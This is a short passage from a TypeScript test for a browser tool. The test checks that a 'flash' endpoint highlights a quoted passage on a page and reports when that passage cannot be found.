  // A jump back lights the passage again (selected on the page for 2 s); one that is gone says so.
  expect((await atlas.call<{ found: boolean }>('POST', `/browser/tabs/${chat.id}/flash`, { passage: 'nine euros', selector: 'body > p#t' })).body).toEqual({ found: true });
  expect(await page('getSelection().toString()')).toBe('nine euros');
  expect((await atlas.call<{ found: boolean }>('POST', `/browser/tabs/${chat.id}/flash`, { passage: 'ten dollars', selector: null })).body).toEqual({ found: false });
});
